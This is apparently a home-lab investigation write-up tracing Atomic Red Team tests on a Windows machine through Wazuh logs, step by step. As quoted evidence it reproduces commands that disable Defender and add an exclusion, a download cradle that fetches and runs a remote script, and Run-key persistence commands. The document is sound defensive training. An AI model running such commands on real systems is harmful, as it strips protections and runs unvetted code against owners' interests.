# Wazuh Home Lab, Part 3b: Investigating the Attack Chain


---

## 1. What this document is

Three Atomic Red Team activities were run on agent-windows:
- weakening Defender;
- installing the test framework;
- testing Registry Run-key persistence.

Together they look exactly like **one attack**: an attacker at the keyboard disables antivirus, downloads tools, sets up a way back in, and then covers their tracks.

This document investigates them **as if you didn't know they were tests**. It follows the chain in the order things happened. Each step explains:
- **what happened**;
- **how we found it**: where we looked, the query, what to click;
- **what it means**.


---

## 2. Investigation basics

Read this once before the chain. Everything later uses it.

### 2.1 The questions an investigation answers

| Question | Answered in |
|---|---|
| **What** happened? | Steps 3–13 |
| **Where**? | agent-windows (192.168.211.30), Wazuh agent 002 |
| **Who**: which account, which program? | Steps 1–2 |
| **How** did it start? | Steps 1–2 |
| **What came next, and is it still there?** | Steps 4–13 |
| **Was it allowed?** | §7 |

### 2.2 Two indexes: alerts and archives

| Index pattern | Contains | Use it for |
|---|---|---|
| `wazuh-alerts-*` | Only events that **matched a rule** (level 3+) | "What did Wazuh flag?" |
| `wazuh-archives-*` | **Every** event the agents sent | Almost all the digging, and proving something did **not** happen |

> 💡 Start in **alerts**, then dig in **archives**. Most Sysmon process starts (event 1) never become alerts; searching alerts for them finds nothing, and that looks like a real negative.

### 2.3 The fields you'll use

On Windows every field starts with `data.win.`:
- `data.win.system.*` describes **the log record**: channel, event ID, and which program *wrote* the log.
- `data.win.eventdata.*` describes **the activity**: which process, file, command.

| Field | What it is | Watch out for |
|---|---|---|
| `data.win.system.eventID` | Type of event | Sysmon: 1 process start, 3 network connection, 11 file created, 12 registry key/value created or deleted, 13 registry value set, 22 DNS lookup. Security: 4624 logon, 4688 process start. PowerShell: 4103 command, 4104 script block. Defender: 5001 protection off, 5007 setting changed |
| `data.win.eventdata.processId` | PID of the process that **did** it | — |
| `data.win.system.processID` | PID of the program that **wrote the log** | For Sysmon that's **Sysmon itself** (2852 here). For PowerShell events it *is* the PowerShell process |
| `data.win.eventdata.processGuid` | Unique ID for **one run** of a process | Safer than a PID; Windows reuses PIDs |
| `data.win.eventdata.parentProcessId` / `parentImage` | Who started the process | Follow it upward to the origin |
| `data.win.eventdata.image` | The program's full path | Stored with **double backslashes** (`C:\\Windows\\…`) |
| `data.win.eventdata.commandLine` | The exact command | Usually the most useful field |
| `data.win.eventdata.logonId` / `targetLogonId` | Logon session ID | Links a process to *how the user logged on* |
| `data.win.eventdata.utcTime` / `data.win.system.systemTime` | When it **happened** (UTC) | +5 h for local time in this lab |
| `timestamp` | When it **arrived** at Wazuh | Can be a minute later (§2.4) |

> ⚠️ **PIDs get reused.** PID 6260 was `TiWorker.exe` at 15:10 and a `cmd.exe` at 15:55. Search a PID with a narrow time window, or use `processGuid`.
>
> ⚠️ **Security 4688 PIDs are hexadecimal.** `0x430` = 1072. Type `0x430` in PowerShell to convert.

### 2.4 Two clocks

- **Event time** (`utcTime`, `systemTime`): when Windows recorded it, in UTC. Here, local = UTC + 5.
- **Arrival time** (`timestamp`, the first column in the dashboard): when Wazuh received it.

Normally they're a second apart. On 7 December, after the agent was overloaded at 15:42, events arrived **up to ~63 s late**. Two rules follow:
1. **Build timelines from event time.**
2. **The dashboard time picker filters on arrival time.** Make search windows a minute or two wider on the late side.

### 2.5 Dashboard clicks

| Task | How |
|---|---|
| Open search | ☰ → **Threat Hunting** → **Events** |
| Alerts or archives | **Index pattern** drop-down, top right |
| Set time | Calendar icon → **Absolute** → start / end → **Update** |
| Add a column | Hover the field in the left list → **+** |
| See one event in full | Expand icon at the row's start → **Table** tab |
| Top values of a field | Click the field name in the left list |

DQL basics:
- `field: value`, combined with `and` / `or` / `not`.
- Lists in brackets: `rule.id: (62152 or 62154)`.
- `*` is a wildcard.
- Not-equal is `not field: value`, never `≠`.
- Never leave placeholder text like `PASTE … HERE` in a query.


---

## 3. The attack chain at a glance

```
09:11  ① Logs on at the console as Administrator
          │
15:13  ② Opens PowerShell from the desktop  (PID 3408 — every later step comes from this one window)
          │
15:14  ③ Blinds antivirus: excludes C:\AtomicRedTeam, then turns real-time protection off
          │
15:40  ④ Downloads and runs a script from the internet  (download cradle)
          │
15:40  ⑤ Contacts GitHub and the PowerShell Gallery
          │
15:40  ⑥ Writes tools into the folder antivirus now ignores
          │
15:41  ⑦ Runs a compiler and "hostname" (the tool checking where it is)
          │
15:42  ⑧ (The Wazuh agent overflows — some logs may be lost)
          │
15:44  ⑨ Downloaded programs are NOT run
          │
15:51  ⑩ Sets up persistence: a Run key that would start a program at every logon
          │
15:51–15:55  ⑪ The persistence never fires (no logon, no program)
          │
15:55  ⑫ Covers tracks: deletes the Run key quietly  — Wazuh does not alert on this
          │
9 Dec  ⑬ State today: key gone, program never existed
```

MITRE ATT&CK techniques along the chain:
- **T1562.001** Impair Defenses
- **T1059.001** PowerShell
- **T1105** Ingress Tool Transfer
- **T1082 / T1033** Discovery
- **T1547.001** Registry Run Keys
- **T1059.003** Windows Command Shell
- **T1070** Indicator Removal

---

## 4. The attack chain, step by step

All times are **local (UTC+5)** and are event times unless marked *(arrival)*.

### Step 1, 09:11:49: Someone logs on at the console as Administrator

**What happened:** the built-in Administrator account logged on **at the machine itself** (not remotely), with full admin rights. This session lasted all day. Everything that follows runs inside it.

**How we found it:** we worked *backwards*. Step 2 shows that the PowerShell window behind every action belongs to logon session **0x11d786**. Logon events (Security 4624) record the same number as `targetLogonId`, so we searched for it.

![App Screenshot](img/1.png)

**The evidence:**

| Field | Value | Meaning |
|---|---|---|
| `systemTime` | 04:11:49Z | **09:11:49 local** |
| `targetUserName` / SID | Administrator / …-500 | The built-in admin account |
| `logonType` | **2** | Interactive, at the keyboard (10 = RDP, 3 = network) |
| `elevatedToken` | %%1842 (yes) | Full administrator rights |
| `targetLogonId` | **0x11d786** | The session ID we'll see on every later step |

**What it means:**  the actor was at the console with full rights. No remote access, no stolen network credentials. Everything they do next is possible because of this.

### Step 2, 15:13:14: PowerShell is opened from the desktop

**What happened:** six hours later, a 64-bit PowerShell window was opened from the desktop. It got **PID 3408**, and this one window is behind every step that follows.

**How we found it:**
- The Defender commands in step 3 came from PID 3408 (in PowerShell's own log).
- To learn where 3408 came from, search its **process start** (Sysmon event 1) in a narrow window, because PIDs get reused.

![App Screenshot](img/2.png)
![App Screenshot](img/3.png)
![App Screenshot](img/4.png)
![App Screenshot](img/5.png)

**The evidence:**

| Field | Value |
|---|---|
| `image` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (64-bit) |
| `parentImage` / `parentProcessId` | `C:\Windows\explorer.exe` / 1348 |
| `user` | AGENT-WINDOWS\Administrator |
| `logonId` | **0x11d786** (the step 1 logon) |

**What it means:** [Certain] a person at the desktop opened PowerShell: the parent is `explorer.exe`, the Windows desktop. It wasn't opened by a service, by Office or by another program.

First search was "PowerShell process starts" without a PID. The result was a **different** PowerShell:
> - 32-bit (`SysWOW64`);
> - started by `wazuh-agent.exe` as SYSTEM;
> - running `secedit /export…` at 09:10 and 09:25.
>
> That's the Wazuh agent's own security check, not the actor (see §5.2). **Always compare a result with what you already know (PID, user, 32/64-bit) before building on it.**

### Step 3, 15:14: Antivirus is blinded

**What happened:** in 7 seconds, the actor:
1. **excluded the folder `C:\AtomicRedTeam`** from Defender scanning;
2. **turned off real-time protection**;
3. a minute later, **checked** that both changes had taken effect.

#### 3a. What Wazuh showed

Three Defender alerts, all only **level 5**:

| Arrival | Rule | Description |
|---|---|---|
| 15:14:02.307 | 62154 | Antimalware platform configuration changed |
| 15:14:03.744 | 62154 | Antimalware platform configuration changed |
| 15:14:09.065 | 62152 | Antivirus real-time protection is disabled |

![App Screenshot](img/6.png)

#### 3b. What actually changed

Never trust the rule name alone. Expand each alert and read the raw values.

**First 62154 = Defender event 5007.** The new value is:
```
HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\AtomicRedTeam = 0x0
```
→ anything put in `C:\AtomicRedTeam` is now **ignored by antivirus**.

![App Screenshot](img/7.png)


**Second 62154 (15:14:03).** An internal Defender setting (`CoreService\SdpFeatures`) is written with no value on either side. [Likely] This is Defender's own side effect of the first change; there's no user command for it in 3c.

**62152 = Defender event 5001**: *"Real-time Protection … was disabled."* The event time is 10:14:08.336 UTC = **15:14:08.3**.

![App Screenshot](img/8.png)

#### 3c. Who typed it

Defender says *what* changed, not *who*. PowerShell module logging (event **4103**) records every command, so we searched it for the same minute.

![App Screenshot](img/9.png)
![App Screenshot](img/11.png)
![App Screenshot](img/12.png)
![App Screenshot](img/13.png)
![App Screenshot](img/14.png)

| Time | Command |
|---|---|
| 15:13:51.709 | `Get-Date -Format "HH:mm:ss"` |
| 15:14:02.133 | `Add-MpPreference -ExclusionPath "C:\AtomicRedTeam"` |
| 15:14:08.532 | `Set-MpPreference -DisableRealtimeMonitoring True` |
| 15:14:57.629 | `Get-MpPreference \| Select-Object DisableRealtimeMonitoring, ExclusionPath` |

All four have **PID 3408**, user Administrator and Runspace **e52b2779-a00e-46c2-99e3-5f7c947fb41c**, so they were typed in one window.

**What it means:**
- [Certain] The Administrator, in PowerShell 3408, blinded antivirus on purpose: exclusion → protection off → checked. The times match Defender's to a fraction of a second.
- [Certain] **The exclusion is the more dangerous change.** It survives even if someone turns protection back on.

> 💡 For PowerShell events, `data.win.system.processID` *is* the PowerShell PID, because PowerShell writes its own log.

### Step 4, 15:40:16: A script is downloaded from the internet and run

**What happened:** after 26 quiet minutes, the same window ran:
```
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
```
- `IWR` **downloads** the script.
- `IEX` **runs** it straight from memory.

This is called a *download cradle*, and it's a favourite attacker technique because nothing is saved to disk first. Rule **91837** (level 4) flagged it.

**How we found it:**
- Step 3 ends at 15:14:57.
- A search of everything after that (alerts, `not rule.id: 67027` to hide routine process alerts) showed **nothing from 15:15 to 15:40**, then a burst at 15:40.
- PowerShell's script-block log (event **4104**) for PID 3408 shows the command.

![App Screenshot](img/15.png)


**What it means:** [Certain] the antivirus-blinding window is now pulling code from the internet. This is the moment the activity turns from "admin changing settings" into a recognisable intrusion pattern.

### Step 5, 15:40–15:41: It contacts GitHub and the PowerShell Gallery

**What happened:** PowerShell 3408 looked up 6 domain names and made 12 network connections in under a minute.

**How we found it:** every download starts with a DNS lookup. Sysmon event **22** records each lookup, and event **3** each connection. We filtered both to process 3408.

![App Screenshot](img/16.png)

| Arrival | Domain | What it's for |
|---|---|---|
| 15:40:20 | `raw.githubusercontent.com` | The install script (step 4) |
| 15:40:30 | `github.com` | Tool archives |
| 15:40:30 | `codeload.github.com` | GitHub's zip downloads |
| 15:40:44 | `cdn.oneget.org` | NuGet package provider |
| 15:40:47 | `www.powershellgallery.com` | PowerShell module (powershell-yaml) |
| 15:41:05 | `devopsgallerystorage.blob.core.windows.net` | The Gallery's file storage |

Open one lookup to see the answer. `cdn.oneget.org` happened at **15:40:28.711** (it arrived 15 s later) and resolved through Microsoft's CDN to `150.171.109.198`.

![App Screenshot](img/17.png)
![App Screenshot](img/18.png)

Then the connections: 12 between 15:40:19 and 15:41:04 *(arrival)*. 4 show a hostname (GitHub ×3, blob storage); **8 show `-`**.

![App Screenshot](img/19.png)

The tools came from GitHub and Microsoft's PowerShell Gallery. No odd or unknown domain appeared.


### Step 6, 15:40–15:44: Tools are written into the folder antivirus ignores

**What happened:** PowerShell 3408 wrote dozens of files. The most important group went **into `C:\AtomicRedTeam`, the folder excluded in step 3**.

**How we found it:**
- This is when Wazuh exploded: **about 90 alerts in 5 minutes**, several at **level 15** ("Executable file dropped in folder commonly used by malware").
- Reading 90 alerts one by one doesn't work, so first we looked at the *shape* of the storm, then listed every file process 3408 created and sorted them by folder.

![App Screenshot](img/20.png)

The files fall into five groups:

| Group | Where | What it is |
|---|---|---|
| 1. Framework | `C:\AtomicRedTeam\invoke-atomicredteam\…` (~49 files) | The tool's PowerShell code, **in the excluded folder** |
| 2. Test library | `C:\AtomicRedTeam\atomics\…`, incl. `AtomicTest.exe` | Test programs, **unpacked** |
| 3. NuGet provider | `…\PackageManagement\ProviderAssemblies\nuget\…` | Needed to install modules (from `cdn.oneget.org`) |
| 4. Compiled helper | `…\Temp\1\nboscwlu\nboscwlu.dll` | C# compiled on the spot (step 7) |
| 5. powershell-yaml | `…\Temp\1\…\powershell-yaml\…`, then `Documents\WindowsPowerShell\Modules\powershell-yaml\…` | A module, unpacked then installed (from the Gallery) |

![App Screenshot](img/21.png)


**What it means:**
- [Certain] Every file group matches a domain from step 5. Nothing is left unexplained.
- The level-15 alerts were about a YAML library and a compiled helper, which are real but not dangerous in themselves.
- [Certain] **The serious part:** executables were staged exactly where step 3 had told antivirus not to look. Steps 3 + 4 + 6 together are a complete "blind the defences, then bring in tools" sequence.

> 💡 Group a storm **by process**, then **by folder**. 90 alerts became five groups.

### Step 7, 15:40–15:44: It runs a compiler and `hostname`

**What happened:** PowerShell 3408 started six programs:
- `csc.exe` ×1 at ~15:40:38, the C# compiler, building the helper DLL from group 4;
- **`HOSTNAME.EXE` ×5** at 15:41:05 (×2), 15:43:38–39 (×2) and 15:44:13.

**How we found it:** Sysmon event **1**, searching for **parent** = 3408.

![App Screenshot](img/22.png)

**What it means:**
- `hostname` prints the machine's name. Attackers run it to learn where they've landed (*discovery*).
- Here, PowerShell's 4104 log shows the tool's own `Get-TargetInfo` function calling `hostname` and `whoami`.
- [Certain] So these were the **tool identifying the machine**, not someone typing discovery commands.


### Step 8, 15:42: The Wazuh agent overflows (some evidence may be lost)

**What happened:** not an attacker action, but it affects everything after it. The burst of activity filled the Wazuh agent's sending queue **twice**. While it was full, events could be dropped.

**How we found it:** Wazuh warns with rules **202** (queue 90% full), **203** (*queue full, events may be lost*) and **205** (back to normal).

![App Screenshot](img/23.png)
![App Screenshot](img/24.png)

| Arrival | Rule | Level | Meaning |
|---|---|---|---|
| 15:42:17 | 202 | 7 | 90% full |
| 15:42:17.536 | **203** | 9 | **Full: events may be lost** |
| 15:42:44 | 205 | 3 | Back to normal |
| 15:42:57 | 202 | 7 | 90% full |
| 15:42:57.087 | **203** | 9 | **Full again** |
| 15:43:20 | 205 | 3 | Back to normal |

**What it means:**
- [Certain] For about **50 seconds**, "no results" doesn't prove "didn't happen".
- [Certain] Afterwards the agent stayed behind. Events from 15:51 arrived **about a minute late**, which is why later search windows are set later.

> 💡 An attacker can flood an agent **on purpose** to hide in the gap. A 203 during an incident is a finding by itself.

### Step 9, 15:44 onwards: The downloaded programs are not run

**What happened:** nothing. The executables from step 6 were unpacked but **never executed**.

**How we found it:** proving that something *didn't* happen needs two independent logs: Sysmon event 1 *and* Windows' own Security 4688. We covered the whole period from 7 Dec 15:00 to now.

![App Screenshot](img/25.png)
![App Screenshot](img/26.png)

**What it means:**
- [Certain] The tools were staged, not used.
- [Likely] This holds even with the step 8 gap: two separate logs, a whole day, and both are empty.

### Step 10, 15:51: Persistence: a Run key is planted

**What happened:** the actor made sure a program would **start automatically every time Administrator logs on**, by adding a value to the registry *Run* key:
```
HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
    "Atomic Red Team" = C:\Path\AtomicRedTeam.exe
```
This is *persistence*: a way back in after a reboot.

#### 10a. Nothing persisted before this

First we checked that the install (steps 4–9) hadn't already created persistence. We looked at the three common methods: Run keys, scheduled tasks (4698) and new services (7045).

![App Screenshot](img/27.png)
![App Screenshot](img/28.png)


#### 10b. The alerts

![App Screenshot](img/29.png)

| Arrival | Rule | Level | Description |
|---|---|---|---|
| 15:52:44 | 91822 | 12 | PowerShell `Invoke-Command` (the tool running the test) |
| 15:52:52.683 | 92052 | 4 | Command prompt started by an abnormal process (PowerShell → cmd) |
| 15:52:52.699 | 92041 | 10 | Value added to registry key has Base64-like pattern (misleading; see §5.3) |
| 15:52:52.731 | **92302** | 6 | **Registry entry to be executed on next logon modified using reg.exe** |

#### 10c. The registry write itself

![App Screenshot](img/30.png)
![App Screenshot](img/31.png)

| Field | Value |
|---|---|
| `eventID` / `eventType` | 13 / SetValue |
| `targetObject` | `HKU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Atomic Red Team` |
| `details` | `C:\Path\AtomicRedTeam.exe`, **what would start at logon** |
| `image` / `processId` | `C:\Windows\System32\reg.exe` / 2360 |
| `utcTime` | 10:51:50.346 = **15:51:50 local** (arrived 15:52:52) |
| `ruleName` | `technique_id=T1060` (Sysmon's old MITRE number; now T1547.001) |

#### 10d. How `reg.exe` was started

`reg.exe` is a normal Windows tool, so what matters is who started it. One search finds both the planting **and** the later cleanup (step 12).

![App Screenshot](img/32.png)

| Event time | Process (PID) | Parent | Command |
|---|---|---|---|
| ~15:51:50 | `cmd.exe` **5460** | 3408 | `"cmd.exe" /c REG ADD "HKCU\…\Run" /V "Atomic Red Team" /t REG_SZ /F /D "C:\Path\AtomicRedTeam.exe"` |
| 15:51:50 | `reg.exe` 2360 | **5460** | `REG ADD … /D "C:\Path\AtomicRedTeam.exe"` |
| 15:55:54.462 | `cmd.exe` **6260** | 3408 | `"cmd.exe" /c REG DELETE "HKCU\…\Run" /V "Atomic Red Team" /f >nul 2>&1` |
| 15:55:54 | `reg.exe` 1072 | **6260** | `REG DELETE … /f` |

>  **The column trap:** our first screenshot of this search showed `2852` on every row. That was `data.win.system.processID`, which is **Sysmon's own PID**. The process's PID is `data.win.eventdata.processId`.

#### 10e. What ran just before

A few seconds before an action often shows preparation, so we searched `whoami.exe`.

![App Screenshot](img/35.png)

The three runs: 15:51:14 (PID 2468), **15:51:49.990** (PID 5368, 0.3 s before the Run key), and **15:55:54.177** (PID 556, 0.3 s before the cleanup).

**What it means:**
- [Certain] The same window (3408) planted persistence through `cmd` → `reg`:
  ```
  explorer.exe (1348)
   └─ powershell.exe 3408   (session 0x11d786)
       ├─ whoami.exe 5368                         15:51:49.990
       └─ cmd.exe 5460 /c REG ADD …
           └─ reg.exe 2360 → Run key SET          15:51:50.346
  ```
- [Likely] The `whoami` runs are the tool's `Get-TargetInfo` (as in step 7). An attacker would check "who am I?" the same way (T1033).

### Step 11, 15:51:50 → 15:55:54: The persistence never fires

**What happened:** nothing, which is the point of this step. A Run key only works if someone **logs on** and the program **exists and runs**. We checked each separately.

**Did anyone log on while the key existed?** Logon types 2 (console), 10 (RDP), 11 (cached).

![App Screenshot](img/33.png)

**Did `AtomicRedTeam.exe` ever run?**

![App Screenshot](img/34.png)

**What it means:** [Certain] no logon happened and the program never ran, so the persistence **was set but never fired**. Step 13 shows the program doesn't even exist.

### Step 12, 15:55:54: Tracks are covered: the Run key is deleted, and Wazuh says nothing

**What happened:** four minutes after planting it, the same window **deleted** the Run key, with output hidden (`>nul 2>&1`). The chain mirrors step 10:
```
powershell.exe 3408
 ├─ whoami.exe 556                                  15:55:54.177
 └─ cmd.exe 6260 /c REG DELETE … >nul 2>&1          15:55:54.462
     └─ reg.exe 1072 (0x430) → Run key DELETED      15:55:54.488
```
(The `cmd` and `reg` rows are already in S-24.)



### Step 13, 9 December: The state today

**What happened:** we checked the endpoint directly. In PowerShell on agent-windows:
```powershell
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
Test-Path "C:\Path\AtomicRedTeam.exe"
```

![App Screenshot](img/36.png)

**What it means:**
- [Certain] The key is gone, and the program it pointed to **never existed**. Even a logon would only have produced "file not found".
- The Defender exclusion and the downloaded tools in `C:\AtomicRedTeam` were **not** removed by the actor. They are still there (they're part of the lab setup).

---



## 5. What we concluded

**The chain is real and it is one actor.** Every step from 15:13 to 15:55 comes from a single PowerShell window (PID 3408). It was opened from the desktop in a console logon by the built-in Administrator (session 0x11d786). No other account, process or remote connection took part.

**Seen with no context, it's a textbook intrusion:**
1. blind the antivirus;
2. download tools with a download cradle;
3. hide them in the excluded folder;
4. plant a Run key for persistence;
5. delete it quietly.

On the evidence alone, an analyst should escalate this as an incident.

**How far it got:**
- The tools were staged but never run.
- The persistence was planted but never fired, pointed at a file that doesn't exist, and was removed.
- The antivirus exclusion and the downloaded tools are **still in place**.

**Was it allowed?** Yes. My test log recorded each start time (15:13:50, 15:40:00, 15:51:24) **before** the matching activity, and every action matches a planned Atomic Red Team step.

So: **true positive** (the alerts were right about what happened), **authorised** (it was a test). Confidence: **high**.



**What remains uncertain:**
- About 50 seconds of possible event loss.
- 8 network connections not individually matched to DNS answers.
- The cleanup `reg.exe` logon session is still to be confirmed.

None of these would change the conclusion.

---


## 6. Investigation lessons

1. **Investigate as if you don't know it's a test.** Bring in the test log only at the verdict.
2. **Alerts first, then archives.** Most of the evidence (process starts, DNS, deletions) never became an alert.
3. **Validate, don't trust the rule name.** "Base64-like" was a plain path; "antivirus disabled" didn't say who.
4. **Pivot across logs for "who".** Defender said *what*; PowerShell 4103 said *who and how*.
5. **PID + Runspace ID tie PowerShell commands to one window.**
6. **Follow parents upward to the origin:** reg → cmd → PowerShell → explorer → logon.
7. **The logon ID connects a process to how the user got in** (`logonId` = `targetLogonId`).
8. **Check every result against what you already know.** The first "PowerShell" found was the Wazuh agent's.
9. **Group a storm, don't read it:** by process, then by folder.
10. **Match network evidence to file evidence.** Anything left over is the lead.
11. **"Not run" needs two independent logs** (Sysmon 1 and Security 4688).
12. **Persistence *set* is not persistence *used*.** Prove the trigger, the payload and the current state separately.
13. **Look for what didn't alert.** The archive shows the gaps in the rules.
14. **Event time ≠ arrival time.** The time picker filters on arrival; timelines use event time.
15. **PIDs are reused.** Use narrow windows or `processGuid`.
16. **`data.win.system.processID` is who *wrote* the log**, not who acted (except for PowerShell's own events).
17. **Security 4688 PIDs are hex.**
18. **Queue-full (203) means "no results" isn't proof** for that window.
19. **An export or screenshot only shows the columns you added.** Add them first.
20. **Never paste placeholder text into a query.** It silently returns nothing.
21. **Check every [Likely] before relying on it.** The `hostname` runs were real, not just code text.
22. **The verdict depends on something outside the SIEM.** Logs prove *what* and *who*; only an authorisation record proves *allowed*.
